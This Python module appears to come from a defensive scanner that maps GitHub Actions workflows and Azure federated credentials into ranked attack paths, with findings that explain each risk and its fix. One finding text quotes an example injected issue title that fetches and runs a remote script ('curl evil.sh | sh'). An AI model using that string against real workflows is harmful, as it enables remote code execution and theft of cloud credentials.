"""Join the GitHub side and the Azure side into ranked attack paths."""

from __future__ import annotations

import hashlib
from collections import defaultdict
from datetime import datetime, timezone

from . import __version__
from .azure import IMPACT_POINTS, SEV_ORDER, Grant, grant_for, graph_grant, scope_kind
from .oidc import (TIERS, Entry, FedCred, candidate_contexts, external_entries, org_member_entries,
                   parse_fedcred, supply_chain_entries, writer_entries)
from .workflows import Job, parse_workflow

TIER_FACTOR = {"external": 1.0, "org_member": 0.85, "supply_chain": 0.8, "writer": 0.65}
DEFAULT_TEMPLATE = ["repo", "context"]

# finding rule -> (title, why it matters, how to fix)
RULES: dict[str, tuple[str, str, str]] = {
    "pwn-request": (
        "Workflow runs pull-request code with deploy privileges",
        "A `pull_request_target` or `workflow_run` workflow checks out the pull request's code and runs it. "
        "It runs with the base repository's identity, so the PR author's code can request an Azure token "
        "that looks like it came from the default branch.",
        "Use `pull_request` for anything that builds or runs PR code. If you need `pull_request_target`, "
        "never check out `github.event.pull_request.head.*`, and keep `id-token: write` out of that job.",
    ),
    "script-injection": (
        "Untrusted text is pasted into a shell command",
        "An issue, PR or comment field is inserted directly into a `run:` script. Anyone can write a title "
        "like `\"; curl evil.sh | sh #` and it runs inside a job that can get an Azure token.",
        "Pass the value through an environment variable (`env: TITLE: ${{ github.event.issue.title }}` then "
        "use `\"$TITLE\"`), and remove `id-token: write` from jobs that handle untrusted input.",
    ),
    "comment-checkout": (
        "A comment command runs pull-request code",
        "Commenting on a pull request triggers a workflow that checks out and runs that PR's code with "
        "base-repository privileges. Anyone can comment on a public repository.",
        "Check `github.event.comment.author_association` is OWNER/MEMBER before doing anything, and never "
        "run PR code in a job that has `id-token: write`.",
    ),
    "unpinned-action": (
        "Unpinned third-party action runs where Azure tokens can be minted",
        "A third-party action is referenced by a tag, not a commit SHA. Whoever controls that tag "
        "(or compromises its maintainer, as in the 2025 tj-actions incident) can make it request an Azure token.",
        "Pin the action to a full commit SHA (`uses: owner/action@<40-char sha> # v2`), or move it to a job "
        "without `id-token: write`.",
    ),
    "org-template-no-repo": (
        "Org-wide OIDC subject doesn't include the repository",
        "The organisation's OIDC subject template leaves out `repo`, so every repository produces the same "
        "subject. Any member who can create a repository can impersonate all of them.",
        "Include `repo` in the subject template (`gh api -X PUT orgs/ORG/actions/oidc/customization/sub` "
        "with `include_claim_keys: [\"repo\", \"context\"]`), or add `repo` to every federated credential.",
    ),
    "fic-trusts-pr": (
        "Azure trusts any pull request",
        "The federated credential accepts the `pull_request` subject. Anyone who can push a branch and open "
        "a PR gets this identity; no review or merge is needed.",
        "Give PR workflows a separate, read-only identity. Bind powerful identities to "
        "`environment:<name>` with required reviewers instead.",
    ),
    "fic-unprotected-branch": (
        "Azure trusts a branch anyone with write access can push to",
        "The federated credential trusts a branch that has no required reviews, so any writer can push a "
        "workflow there and receive the identity.",
        "Protect the branch (required reviews, no direct pushes), or better, trust a protected "
        "`environment:` instead of a branch.",
    ),
    "fic-wildcard": (
        "Wildcard federated credential",
        "A flexible federated credential uses `*`, so it accepts subjects for branches, environments or repos "
        "that were never intended (including ones an attacker creates).",
        "Replace the wildcard with exact subjects, one credential per branch or environment you deploy from.",
    ),
    "fic-missing-environment": (
        "Azure trusts an environment that doesn't exist",
        "The federated credential trusts `environment:<name>`, but the repository has no such environment. "
        "GitHub creates it on first use with no protection rules, so any writer can deploy to it.",
        "Create the environment with required reviewers and a deployment-branch policy before trusting it.",
    ),
    "env-no-reviewers": (
        "Deployment environment has no protection",
        "The environment that Azure trusts has no required reviewers and allows deploys from branches any "
        "writer can push to.",
        "Add required reviewers and restrict deployment branches to protected ones.",
    ),
    "fic-trusts-tags": (
        "Azure trusts tags anyone can push",
        "The credential trusts a tag subject, and tags aren't protected, so any writer can push a matching tag.",
        "Protect release tags with a ruleset, or deploy releases through a protected environment.",
    ),
    "excessive-role": (
        "CI identity has far more access than deploying needs",
        "This identity can be reached from GitHub and holds a role that controls a whole subscription or more. "
        "Every weakness on the GitHub side becomes a full cloud compromise.",
        "Grant only what the deployment needs (for example AcrPush on one registry, Website Contributor on "
        "one app) at the narrowest scope.",
    ),
    "graph-permission": (
        "CI identity can change the Entra tenant",
        "This identity holds a Microsoft Graph application permission that lets it take over the tenant.",
        "Remove directory-wide Graph permissions from CI identities. Do tenant changes through reviewed, "
        "human-approved processes.",
    ),
}

ENTRY_RULE = {"writer-pr": "fic-trusts-pr", "writer-branch": "fic-unprotected-branch",
              "writer-env": "env-no-reviewers", "missing-environment": "fic-missing-environment",
              "writer-tag": "fic-trusts-tags"}


def _sev(points: float) -> str:
    if points >= 7:
        return "critical"
    if points >= 5:
        return "high"
    if points >= 3:
        return "medium"
    return "low"


def _pid(*parts: str) -> str:
    return hashlib.sha1("|".join(parts).encode()).hexdigest()[:12]


def analyze(snapshot: dict) -> dict:
    gh, az = snapshot.get("github", {}), snapshot.get("azure", {})
    org = gh.get("org", "org")
    org_template = gh.get("oidc_sub_template") or DEFAULT_TEMPLATE
    repos = gh.get("repos", [])

    # --- Azure side -----------------------------------------------------------
    identities = {i["id"]: i for i in az.get("identities", [])}
    resources = az.get("resources", [])
    subscriptions = {s["id"]: s.get("management_group") for s in az.get("subscriptions", [])}
    from . import azure as _az
    _az.SUB_NAMES.clear()
    _az.SUB_NAMES.update({s["id"].lower(): s.get("name") or s["id"] for s in az.get("subscriptions", [])})
    creds: list[FedCred] = []
    for ident in identities.values():
        for raw in ident.get("federated_credentials", []):
            fc = parse_fedcred(ident["id"], raw)
            if fc.is_github:
                creds.append(fc)
    grants: dict[str, list[Grant]] = defaultdict(list)
    for ra in az.get("role_assignments", []):
        if ra["principal_id"] in identities:
            grants[ra["principal_id"]].append(grant_for(ra["principal_id"], ra["role"], ra["scope"],
                                                         resources, subscriptions))
    for ident in identities.values():
        for perm in ident.get("graph_permissions", []):
            grants[ident["id"]].append(graph_grant(ident["id"], perm))

    # --- GitHub side ----------------------------------------------------------
    jobs_by_repo: dict[str, list[Job]] = {}
    entries: list[Entry] = []
    union = {"branch": set(), "env": set(), "tag": set()}
    for repo in repos:
        jobs = []
        for path, text in (repo.get("workflows") or {}).items():
            jobs += parse_workflow(path, text)
        jobs_by_repo[repo["name"]] = jobs
        template = repo.get("oidc_sub_template") or org_template
        cands = candidate_contexts(repo, creds, org)
        for k in union:
            union[k] |= cands[k]
        entries += writer_entries(org, repo, template, cands)
        entries += external_entries(org, repo, template, jobs)
        entries += supply_chain_entries(org, repo, template, jobs)
    entries += org_member_entries(org, org_template, union)

    # --- Join -----------------------------------------------------------------
    best: dict[tuple, tuple[Entry, FedCred]] = {}
    for e in entries:
        for fc in creds:
            if not fc.accepts(e.subject):
                continue
            k = (e.tier, e.repo, e.job or "", fc.identity_id, fc.name)
            cur = best.get(k)
            # prefer an open entry over a defended one
            if cur is None or (cur[0].barrier and not e.barrier):
                best[k] = (e, fc)

    paths: list[dict] = []
    findings: dict[str, dict] = {}
    repo_by_name = {r["name"]: r for r in repos}

    def add_finding(rule: str, where: str, detail: str, path_id: str, sev: str, open_: bool) -> str:
        fid = _pid(rule, where)
        f = findings.get(fid)
        if f is None:
            title, why, fix = RULES[rule]
            f = findings[fid] = {"id": fid, "rule": rule, "title": title, "why": why, "fix": fix,
                                 "where": where, "detail": detail, "paths": [], "open_paths": 0,
                                 "severity": "low"}
        if path_id not in f["paths"]:
            f["paths"].append(path_id)
            if open_:
                f["open_paths"] += 1
                if SEV_ORDER.index(sev) < SEV_ORDER.index(f["severity"]):
                    f["severity"] = sev
        return fid

    for (tier, repo_name, job, ident_id, _), (e, fc) in best.items():
        ident = identities[ident_id]
        for g in grants.get(ident_id, []) or [None]:
            impact = g.impact if g else "low"
            points = IMPACT_POINTS[impact] * TIER_FACTOR[tier]
            sev = _sev(points)
            open_ = e.barrier is None
            pid = _pid(tier, repo_name, e.context, job, ident_id, fc.name, g.role if g else "", g.scope if g else "")
            causes = []
            for r in (e.reasons if open_ else []):
                rule = ENTRY_RULE.get(r, r)
                if rule == "fic-unprotected-branch" and fc.flexible and "*" in fc.pattern:
                    rule = "fic-wildcard"
                if rule in ("pwn-request", "script-injection", "comment-checkout", "unpinned-action"):
                    where = f"{repo_name}: {e.job}"
                elif rule == "org-template-no-repo":
                    where = f"GitHub org {org}"
                elif rule == "env-no-reviewers":
                    where = f"{repo_name}: environment {e.context.split(':', 1)[1]}"
                else:
                    where = f"{ident['name']}: credential {fc.name}"
                causes.append(add_finding(rule, where, fc.pattern if where.startswith(ident["name"]) else e.how,
                                          pid, sev, open_))
            if open_ and fc.flexible and "*" in fc.pattern and "fic-wildcard" not in [findings[c]["rule"] for c in causes]:
                causes.append(add_finding("fic-wildcard", f"{ident['name']}: credential {fc.name}",
                                          fc.pattern, pid, sev, open_))
            broad = g is not None and g.kind == "rbac" and scope_kind(g.scope) in ("subscription", "management_group")
            if open_ and g is not None and g.kind == "rbac" and (g.impact == "critical" or (broad and g.impact == "high")):
                causes.append(add_finding("excessive-role", f"{ident['name']}: {g.label}", g.meaning, pid, sev, open_))
            if open_ and g and g.kind == "graph" and g.impact in ("critical", "high"):
                causes.append(add_finding("graph-permission", f"{ident['name']}: {g.role}", g.meaning, pid, sev, open_))

            target = g.label if g else "no Azure roles"
            paths.append({
                "id": pid,
                "tier": tier,
                "tier_label": TIERS[tier],
                "repo": repo_name,
                "repo_visibility": repo_by_name.get(repo_name, {}).get("visibility", "private"),
                "entry": {"how": e.how, "context": e.context, "subject": e.subject, "job": e.job},
                "credential": {"name": fc.name, "pattern": fc.pattern, "flexible": fc.flexible},
                "identity": {"id": ident_id, "name": ident["name"], "kind": ident.get("kind", "app")},
                "grant": None if not g else {
                    "role": g.role, "scope": g.scope, "label": g.label, "impact": g.impact,
                    "meaning": g.meaning, "kind": g.kind,
                    "resources": [{"name": r["name"], "type": r["type"], "id": r["id"],
                                   "prod": (r.get("tags") or {}).get("env") == "prod"} for r in g.resources][:30],
                },
                "target": target,
                "severity": sev if open_ else "defended",
                "score": round(points * 10) if open_ else 0,
                "blocked_by": e.barrier,
                "causes": causes,
            })

    paths.sort(key=lambda p: (-p["score"], p["tier"], p["repo"]))
    flist = sorted(findings.values(), key=lambda f: (SEV_ORDER.index(f["severity"]) if f["open_paths"] else 9,
                                                      -f["open_paths"]))
    open_paths = [p for p in paths if p["severity"] != "defended"]
    by_sev = {s: sum(1 for p in open_paths if p["severity"] == s) for s in SEV_ORDER}

    return {
        "tool_version": __version__,
        "generated_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "snapshot_name": snapshot.get("name", org),
        "org": org,
        "tenant": az.get("tenant", {}),
        "summary": {
            "repos": len(repos),
            "workflows": sum(len(r.get("workflows") or {}) for r in repos),
            "oidc_jobs": sum(1 for js in jobs_by_repo.values() for j in js if j.id_token),
            "identities": len(identities),
            "federated_credentials": len(creds),
            "open_paths": len(open_paths),
            "defended_paths": len(paths) - len(open_paths),
            "by_severity": by_sev,
            "worst": next((s for s in SEV_ORDER if by_sev[s]), None),
        },
        "paths": paths,
        "findings": flist,
        "inventory": {
            "repos": [{
                "name": r["name"], "visibility": r.get("visibility", "private"),
                "default_branch": r.get("default_branch", "main"),
                "jobs": [{"key": j.key, "triggers": sorted(j.triggers), "id_token": j.id_token,
                          "environment": j.environment, "azure_login": j.azure_login,
                          "risks": j.external_exec_reasons + (["unpinned-action"] if j.unpinned_third_party else [])}
                         for j in jobs_by_repo[r["name"]]],
            } for r in repos],
            "identities": [{
                "id": i["id"], "name": i["name"], "kind": i.get("kind", "app"),
                "credentials": [{"name": c.name, "pattern": c.pattern, "flexible": c.flexible}
                                for c in creds if c.identity_id == i["id"]],
                "grants": [{"label": g.label, "impact": g.impact} for g in grants.get(i["id"], [])],
            } for i in identities.values()],
        },
    }


def diff_reports(base: dict, head: dict) -> dict:
    """New and closed open-paths between two analyses (for pull requests)."""
    bo = {p["id"]: p for p in base["paths"] if p["severity"] != "defended"}
    ho = {p["id"]: p for p in head["paths"] if p["severity"] != "defended"}
    return {"new": [ho[k] for k in ho if k not in bo], "closed": [bo[k] for k in bo if k not in ho]}
